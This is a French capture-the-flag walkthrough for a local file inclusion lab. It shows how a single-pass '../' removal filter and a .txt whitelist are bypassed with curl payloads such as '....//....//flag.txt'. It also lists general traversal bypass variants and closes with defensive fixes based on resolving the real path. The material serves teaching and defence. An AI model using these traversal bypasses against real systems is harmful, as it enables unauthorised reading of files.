# L'Archiviste Méfiant — LFI avec Filtre Contournable (Difficile)

Challenge cible : **http://localhost:5017/**. Cette fois, une vraie tentative de filtrage est en
place — mais elle a un angle mort précis.

## Résumé

Ce poste empile deux protections qui semblent raisonnables sur le papier : une liste blanche
d'extension (`.txt` uniquement) et un filtre anti-traversal qui retire les séquences `../`. Les
deux ont un défaut distinct, et il faut comprendre pourquoi chacune échoue pour progresser.

## Sous-types

### Liste blanche d'extension — ne protège que la destination, pas le chemin
Vérifier que le nom se termine par `.txt` ne dit RIEN sur les dossiers traversés pour y arriver.
Si le fichier visé se termine déjà par l'extension autorisée (ce qui est le cas ici), cette
vérification ne bloque absolument rien.

### Filtre anti-traversal en une seule passe — le piège classique
Le code retire `../` avec un simple `.replace("../", "")`. Problème : cette opération ne s'exécute
**qu'une seule fois**, pas en boucle. Si la chaîne contient des points et barres superposés, le
retrait d'un `../` peut en "reconstituer" un nouveau juste à côté — c'est déjà mentionné en passant
dans `courses/04-lfi-path-traversal.md`, ce poste te fait le prouver toi-même.

## 1. Vérifier que les protections sont bien là

```bash
curl -s "http://localhost:5017/?doc=../../flag.txt"
```

Le document est "introuvable" : le `../../` a bien été retiré par le filtre avant l'ouverture du
fichier.

```bash
curl -s "http://localhost:5017/?doc=../../flag"
```

Sans l'extension `.txt`, c'est carrément rejeté par la liste blanche, avant même d'essayer d'ouvrir
quoi que ce soit.

## 2. Comprendre précisément ce que fait le filtre

En Python, `"....// ".replace("../", "")` ne s'exécute qu'une fois sur toute la chaîne — il cherche
et retire chaque occurrence de `../` trouvée, **mais ne revérifie jamais le résultat après coup**.
Teste ce raisonnement toi-même :

```bash
python3 -c "print('....//....//flag.txt'.replace('../', ''))"
# -> ../../flag.txt
```

En doublant les points et les barres, on reconstruit exactement la séquence de traversal visée,
UNE FOIS le filtre appliqué. Le filtre croit avoir nettoyé la chaîne ; en réalité, il vient de la
fabriquer.

## 3. Exploiter le contournement

```bash
curl -s "http://localhost:5017/?doc=....//....//flag.txt"
```

Cette chaîne : (1) se termine par `.txt` → passe la liste blanche, (2) après le retrait de ses deux
occurrences de `../`, redevient `../../flag.txt` → remonte de `/app/archives` à la racine du
conteneur et lit `/flag.txt`.

## 4. Généraliser le principe

Ce même raisonnement s'applique à n'importe quel filtre qui **retire** un motif sans reboucler
jusqu'à stabilité :

```
....//                  ->  ../          (le cas de ce challenge)
..././                  ->  ../          (variante avec un point intercalé)
..;/                    ->  parfois interprété comme ../ par certains serveurs Java/Tomcat
```

La règle générale : si tu vois un filtre qui *retire* une sous-chaîne dangereuse, demande-toi
toujours s'il reboucle jusqu'à ce que plus aucune occurrence ne subsiste, ou s'il ne fait qu'un
seul passage.

## Défense

- Ne jamais nettoyer une entrée en **retirant** un motif : nettoyer en **validant** le résultat
  final à la place. La bonne approche reste la résolution de chemin + vérification de préfixe,
  déjà vue dans les deux autres postes LFI :

```python
import os
base = os.path.realpath("/app/archives")
target = os.path.realpath(os.path.join(base, doc))
if not target.startswith(base + os.sep):
    return "Accès refusé", 400
```

  Cette approche ne se laisse pas tromper par le dédoublement de motifs, parce qu'elle ne regarde
  jamais la CHAÎNE de caractères — elle regarde le CHEMIN RÉEL, une fois tous les `..` résolus par
  le système de fichiers lui-même.
- Si un filtre par retrait de motif est malgré tout utilisé (déconseillé), le faire tourner en
  boucle jusqu'à ce qu'une passe supplémentaire ne change plus rien :

```python
while "../" in name:
    name = name.replace("../", "")
```

  (Cette version corrigée serait déjà bien plus solide — mais la résolution de chemin réelle reste
  la seule méthode réellement fiable.)
- Une liste blanche d'extension est une bonne pratique complémentaire, mais ne doit jamais être
  confondue avec une protection contre le traversal : ce sont deux problèmes différents.
